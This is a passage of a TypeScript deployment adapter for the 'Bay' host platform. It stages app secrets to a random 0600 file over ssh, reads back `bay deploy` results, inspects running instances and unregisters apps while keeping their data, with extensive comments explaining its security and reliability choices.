   * single-quotes it for the remote shell. Bay decodes it strictly and
   * applies its own bounds for an app's layer, so its refusal (see
   * {@link explain}) is the authoritative check; the schema only catches the
   * shape. Sending nothing is meaningful too: Bay drops the declaration an
   * earlier release made, because the policy describes this release.
   *
   * Refused for a static site rather than dropped: it has no process and no
   * database, so a policy there is a config mistake worth hearing about.
   */
  protected backupPolicy(
    ctx: InfraContext<BayEnvironmentOptions>,
  ): string | undefined {
    const backup = ctx.options.backup;
    if (!backup || Object.keys(backup).length === 0) {
      return undefined;
    }
    if (this.slices.isStaticBuild(this.buildOptions)) {
      throw new AlephaError(
        `Environment "${ctx.env}" sets \`backup\`, but ${ctx.project} is a static site: it has no ` +
          "database for Bay to back up. Remove `backup` from this environment in alepha.config.ts.",
      );
    }
    return JSON.stringify(backup);
  }

  /**
   * Where a deploy's secrets wait on the host, for the seconds between being
   * written and being consumed.
   *
   * `/tmp` because it is the one directory both parties can reach: the file is
   * written by the deploying user over ssh and read by `bay serve` as root.
   * The name is 16 random bytes, which is the real defence  -  a predictable
   * path on a shared box can be pre-created by another user as a symlink, and
   * `cat >` would write the secrets straight through it. Bay refuses a symlink
   * as well (`O_NOFOLLOW`), so both ends have to fail before that works.
   */
  protected secretsPath(): string {
    return `/tmp/.bay-secrets-${randomBytes(16).toString("hex")}`;
  }

  /**
   * The shape a staged secrets path is allowed to have.
   *
   * The value is generated a few lines above, so this can never fire today.
   * It is here for the day someone makes the directory configurable: the path
   * goes into a remote shell command that is deliberately NOT argv-quoted (see
   * {@link stageSecrets}), and this is what stands in for the quoting.
   */
  protected readonly secretsPathPattern = /^\/tmp\/\.bay-secrets-[0-9a-f]{32}$/;

  /**
   * Writes this deploy's secrets to the host, and returns where.
   *
   * Returns `undefined` when there is nothing to send, which is what keeps
   * `--secrets-file` off the deploy command line for an app that has no
   * secrets  -  and off it entirely for a host whose `bay` is older.
   *
   * `umask 077; cat > PATH` rather than `scp`. Two reasons, and the first is
   * the one that matters: `scp` reproduces the LOCAL file's mode, so a
   * developer with a lax umask ships a world-readable secrets file, and a
   * chmod afterwards leaves a window where it is readable. Setting the umask
   * before the redirect means the file is 0600 from the instant it exists.
   * The second is that the adapter already drives `ssh` and needs no second
   * transport.
   *
   * This is the one remote command not built through {@link remote}: it is a
   * shell snippet (`;` and `>` are the point of it), and argv-quoting would
   * turn it into a command named "umask". {@link secretsPathPattern} is the
   * guard that replaces the quoting.
   */
  protected async stageSecrets(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<string | undefined> {
    const { secrets, platformOwned } = await this.selectAppSecrets(ctx);
    const names = Object.keys(secrets).sort();
    if (platformOwned.length > 0) {
      // Said out loud rather than dropped. A user who put DATABASE_URL in
      // `.env.production` and cannot find it on the host should learn here
      // that it is not theirs to set.
      this.log.info(
        `Not pushed  -  Bay writes these itself, or the framework defaults them: ${platformOwned
          .sort()
          .join(", ")}.`,
      );
    }
    if (names.length === 0) {
      this.log.info(
        `No secrets to send: nothing ${ctx.project} declares via $env is set in ` +
          `.env.${ctx.env} or in this environment.`,
      );
      return undefined;
    }

    const payload = this.encodeAssignments(secrets);
    const path = this.secretsPath();
    this.assertSafe("secrets file path", path, this.secretsPathPattern);
    const host = this.host(ctx);
    await run({
      name: `stage secrets → ${host}`,
      handler: async () => {
        try {
          await this.shell.run(
            ["ssh", "-o", "BatchMode=yes", host, `umask 077; cat > ${path}`],
            { capture: true, stdin: new TextEncoder().encode(payload) },
          );
        } catch (error) {
          throw this.explain(host, error);
        }
        this.log.info(
          `Staged ${names.join(", ")} for ${ctx.project}/${ctx.env}. ` +
            "Bay merges them before the release is swapped in, so the app boots with them.",
        );
      },
    });
    return path;
  }

  /**
   * Removes a staged secrets file the deploy never got to consume.
   *
   * Deliberately swallows everything. It runs on a path where something has
   * already failed, and the caller is about to throw the error that actually
   * explains the deploy  -  replacing it with an `rm` failure would bury it.
   */
  protected async sweepSecrets(
    ctx: InfraContext<BayEnvironmentOptions>,
    path: string,
  ): Promise<void> {
    try {
      await this.remote(ctx, ["rm", "-f", path]);
    } catch {
      this.log.debug(`Could not remove the staged secrets file at ${path}.`);
    }
  }

  /**
   * Pulls the served URL out of what `bay deploy` printed.
   *
   * Returns nothing when the answer is not JSON, rather than turning the text
   * into a link. Anything but JSON means something other than `bay deploy`
   * answered  -  a login banner, a shell error  -  and reporting one of those as
   * an address is how `up` finishes green pointing at nothing.
   */
  protected deployedUrl(answer: string): string | undefined {
    try {
      const parsed = JSON.parse(answer);
      return typeof parsed?.url === "string" ? parsed.url : undefined;
    } catch {
      return undefined;
    }
  }

  /**
   * Where the instance's `APP_SECRET` came from, out of what `bay deploy`
   * printed: `kept`, `snapshot`, `lore` or `minted`. A recovered host that
   * minted a new key over restored data signs every MFA user out, and Bay
   * also says that as a warning; the source is printed on every deploy so a
   * new key is never silent.
   */
  protected appSecretSource(answer: string): string | undefined {
    try {
      const source = JSON.parse(answer)?.appSecret;
      return typeof source === "string" && source ? source : undefined;
    } catch {
      return undefined;
    }
  }

  /**
   * What Bay warned about the database, out of what `bay deploy` printed.
   *
   * A failed auto-restore does not fail the deploy: the app starts on an empty
   * database, and the URL alone would report that as a success.
   */
  protected restoreWarning(answer: string): string | undefined {
    try {
      const warning = JSON.parse(answer)?.restore?.warning;
      return typeof warning === "string" ? warning : undefined;
    } catch {
      return undefined;
    }
  }

  /**
   * Migrations are the app's own business.
   *
   * Alepha runs them during its own boot as soon as `migrations/` is present
   * next to the bundle, and `alepha pack` always includes it. A migrate step
   * here would either duplicate that or race it.
   */
  async migrate(): Promise<void> {}

  // -------------------------------------------------------------------------
  // secrets (the file `bay deploy --secrets-file` reads)
  // -------------------------------------------------------------------------

  /**
   * The keys Bay writes into every instance's `.env` itself.
   *
   * A mirror of `bayOwnedKeys` in Bay's `internal/deploy/deploy.go` (`bay/` in
   * this repository), which is the authority  -  Bay REFUSES a push containing
   * one of these, naming it.
   * Filtering here turns that refusal into a skipped key with a log line
   * instead of a failed deploy, which matters because a workspace's
   * `.env.production` legitimately carries `APP_SECRET` and `DATABASE_URL` for
   * the platform it was first written for.
   *
   * The copy is guarded rather than trusted: `BayAdapter.spec.ts` reads the Go
   * source and fails if the two lists diverge. Without that, a key added on
   * the Go side would not break anything here  -  it would just start failing
   * every deploy of any app that happens to set it.
   *
   * The set itself is {@link BAY_OWNED_SECRET_KEYS}, declared beside the
   * platform-wide list: Lore answers a Bay machine's secret pull from a
   * Worker, which cannot import this adapter.
   */
  static readonly BAY_OWNED_KEYS: ReadonlySet<string> = BAY_OWNED_SECRET_KEYS;

  /**
   * Everything this adapter refuses to push, in one set.
   *
   * The union of the platform-wide list (binding vars, framework infra knobs)
   * and Bay's own. Built once rather than tested twice per key, so there is a
   * single answer to "would this key be pushed?" for a test to point at.
   */
  static readonly EXCLUDED_KEYS: ReadonlySet<string> = new Set([
    ...EXCLUDED_SECRET_KEYS,
    ...BayAdapter.BAY_OWNED_KEYS,
  ]);

  /**
   * Selects which of the app's env keys are its own secrets, and their values.
   *
   * **The allowlist is the app's own `$env` declarations**, read from
   * `dist/manifest.json` at build time  -  the same source Cloudflare uses, and
   * the reason `process.env` can be consulted at all. A value resolves from
   * `.env.<env>[.local]` first and from `process.env` second, so CI can deliver
   * secrets through the job environment with no `.env` file on the runner,
   * while `PATH`, `GITHUB_TOKEN` or `AWS_SECRET_ACCESS_KEY` still have no way
   * in: they are not on the list, so they are never looked up. The key set is
   * never derived from `process.env` itself  -  that would put the whole
   * deploying environment in scope, and is the one change that would turn this
   * into a leak.
   *
   * With no readable manifest the `.env.<env>` file's own keys are the
   * allowlist, which is equally bounded.
   */
  protected async selectAppSecrets(
    ctx: InfraContext<BayEnvironmentOptions>,
  ): Promise<{
    secrets: Record<string, string>;
    platformOwned: string[];
  }> {
    // The key set every adapter resolves the same way (`../secretKeys.ts`):
    // `infra().secrets.keys`, else the manifest's `env` (or the `.env.<env>`
    // keys) unioned with the `.env.<env>.local` keys.
    const { keys, envVars } = await resolveSecretKeySet({
      fs: this.fs,
      envUtils: this.envUtils,
      root: ctx.root,
      env: ctx.env,
      keys: this.options?.secrets?.keys,
    });

    return selectSecrets({
      keys,
      envVars,
      excluded: BayAdapter.EXCLUDED_KEYS,
    });
  }

  /**
   * Nothing to do here, and that is the fix rather than the bug.
   *
   * **This override is deliberately empty, and must not be deleted.** An empty
   * `secrets()` on this adapter is exactly what the silent-no-op bug looked
   * like, so a future reader finding no override at all would be right to
   * assume Bay had regressed to pushing nothing. It has not: the secrets ride
   * the deploy.
   *
   * `InfraOrchestrator.up()` calls `deploy()` and then `secrets()`, and
   * that order is the problem, not the solution. Pushing afterwards means the
   * app boots once WITHOUT its secrets, and a failure at that step lands after
   * the code already has  -  a half-deployed release serving without its
   * configuration. So {@link deploy} stages them to a 0600 file on the host and
   * passes `--secrets-file`; Bay merges them during provision, before the
   * release is swapped in and before the process starts. There is no window.
   *
   * `bay env set` is still the way to change a running app's configuration
   * without redeploying it  -  see {@link inspect}, which reads the result back.
   */
  override async secrets(): Promise<void> {}

  /**
   * Renders the file `bay deploy --secrets-file` reads.
   *
   * One `KEY=VALUE` per line, so a value containing a newline would arrive as
   * two variables  -  the second one a fragment of a secret, under a name the
   * parser would reject or, worse, accept. Refused here with the key named,
   * rather than sent and silently truncated.
   */
  protected encodeAssignments(secrets: Record<string, string>): string {
    return `${Object.entries(secrets)
      .sort(([a], [b]) => a.localeCompare(b))
      .map(([key, value]) => {
        if (/[\r\n]/.test(value)) {
          throw new AlephaError(
            `${key} contains a newline, and Bay's environment format is one KEY=VALUE per line. ` +
              "Encode it (base64, JSON) before putting it in the .env file.",
          );
        }
        return `${key}=${value}`;
      })
      .join("\n")}\n`;
  }

  /**
   * The names of the variables actually set on the instance, asked of the host.
   *
   * Names only  -  `bay env list` never answers with a value, so neither does
   * this. Bay's own keys are reported separately by the host and deliberately
   * dropped here: `APP_SECRET` and `DATABASE_URL` exist on every instance and
   * listing them as this app's secrets would drown the two the author set.
   */
  protected async instanceSecrets(
    ctx: InfraContext<BayEnvironmentOptions>,
    host: string,
    name: string,
  ): Promise<SecretState[]> {
    // The instance's own name, which for a stack member is `<stack>.<service>`
    // and came back from the Bay: checked before it reaches a command line.
    this.assertSafe("instance name", name, this.appKeyPattern);
    let answer: string;
    try {
      answer = await this.remote(
        ctx,
        this.bayArgv(ctx, ["env", "list", `${name}/${ctx.env}`]),
      );
    } catch (error) {
      throw this.explain(host, error);
    }
    let parsed: unknown;
    try {
      parsed = JSON.parse(answer.trim() || "{}");
    } catch {
      throw new AlephaError(
        `Bay at ${host} answered \`bay env list\` with something other than JSON: ${answer.slice(0, 300)}`,
      );
    }
    const keys = (parsed as { app?: string[] | null } | null)?.app ?? [];
    return keys
      .filter((name): name is string => typeof name === "string")
      .map((name) => ({ name, deployed: true }));
  }

  async inspect(
    ctx: InfraContext<BayEnvironmentOptions>,
    _run: RunnerMethod,
  ): Promise<InfraState> {
    const host = this.host(ctx);
    // Both go on a command line below, once there is an app to ask about.
    this.assertSafe("app name", ctx.project, this.appKeyPattern);
    this.assertSafe("environment", ctx.env, this.appKeyPattern);
    const stack = this.stack(ctx);
    const instances = await this.listInstances(ctx, host);

    // In a stack, this app is the member whose service runs it, named
    // `<stack>.<service>` on the Bay and shown as `<stack>/<env>/<service>`.
    const mine = instances.filter((a) =>
      stack
        ? a.stack === stack &&
          a.env === ctx.env &&
          a.serviceKind === "app" &&
          a.stackApp === ctx.project
        : a.name === ctx.project && a.env === ctx.env,
    );
    // Asked of the host, not assumed. `secrets: []` used to mean "this adapter
    // cannot answer" and read as "none are configured"  -  the same silence that
    // let a whole `.env.production` go unpushed without a word. With nothing
    // deployed there is genuinely no instance and no `.env`, and the empty
    // list is then the true answer rather than a stand-in for one.
    const secrets =
      mine.length > 0
        ? await this.instanceSecrets(ctx, host, mine[0].name)
        : [];
    return {
      workers: mine.map((a) => ({
        name: stack ? `${stack}/${a.env}/${a.service}` : `${a.name}/${a.env}`,
        exists: true,
        // `domains` is the live field, canonical first. `domain` is
        // `LegacyDomain` on the Go side  -  folded into `domains` and cleared on
        // load, so it is absent from anything a current Bay writes. Reading
        // only it reported `undefined` for every app.
        detail: a.domains?.[0] ?? a.domain,
        version: a.release,
      })),
      // Bay provisions these itself, from the manifest, and exposes no
      // inventory of them. Reporting empty lists is honest; inventing entries
      // from the manifest would report intent as fact.
      databases: [],
      buckets: [],
      kvNamespaces: [],
      queues: [],
      secrets,
    };
  }

  /**
   * Unregisters the app, keeping its data.
   *
   * Deliberately divergent from Cloudflare, where teardown really destroys. On
   * Cloudflare the data lives in D1 and R2, which outlive the worker; on Bay the
   * database and the uploads sit in the app's own directory, so a naive teardown
   * would delete them with no way back. "Stop serving this" is the usual intent,
   * and destroying data has to be asked for  -  `bay remove --purge`, on the host.
   */
  async teardown(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<void> {
    const host = this.host(ctx);
    this.assertSafe("app name", ctx.project, this.appKeyPattern);
    this.assertSafe("environment", ctx.env, this.appKeyPattern);
    const stack = this.stack(ctx);
    if (stack) {
      // `bay remove` on one member would leave the stack's compose file naming
      // a service Bay no longer runs, and the next stack deploy would bring it
      // back. A stack is taken down as a whole, on purpose, on the host.
      throw new AlephaError(
        `${ctx.project} is deployed into stack ${stack}/${ctx.env}, which is removed as a whole: ` +
          `remove its service from compose.yml and redeploy the stack, or run bay stack destroy ${stack}/${ctx.env} on ${host}.`,
      );
    }

    await run({
      name: `remove ${ctx.project}/${ctx.env}`,
      handler: async () => {
        try {
          await this.remote(
            ctx,
            this.bayArgv(ctx, ["remove", `${ctx.project}/${ctx.env}`]),
          );
        } catch (error) {
          const detail = String(
            (error as { stderr?: string })?.stderr ||
              (error as Error)?.message ||
              error,
          );
          // Already gone is the outcome `down` asked for. Failing here would
          // make a re-run of a partly-finished teardown impossible. Both
          // patterns are word-bounded: Bay echoes the app name back in some
          // errors, and an app legitimately named e.g. "app404" must not have
          // an unrelated failure read as "already removed" just because its
          // own name contains "404".
          if (!/\bunknown app\b|\b404\b/i.test(detail)) {
            throw this.explain(host, error);
          }
          this.log.info(
            `${ctx.project}/${ctx.env} was not deployed on ${host}. Nothing to remove.`,
          );
          return;
        }
        this.log.info(
          `Removed ${ctx.project}/${ctx.env} from ${host}. Its database and uploads are kept on the host.`,
        );
      },
    });
  }
}

/**
 * One instance as `bay list` answers it: `state.App` on the Go side, with
 * only the fields this adapter reads.
 */
interface BayInstance {
  name: string;
  env: string;
  domains?: string[];
  domain?: string;
  release: string;
  /**
   * Set on a stack member: its stack, its service, and whether it is an app
   * service (`"app"`, run by Bay) or one Compose runs (`"service"`).
   */
  stack?: string;
  service?: string;
  serviceKind?: string;
  /**
   * The app an app service runs, its `x-lore.app`.
   */
  stackApp?: string;
}
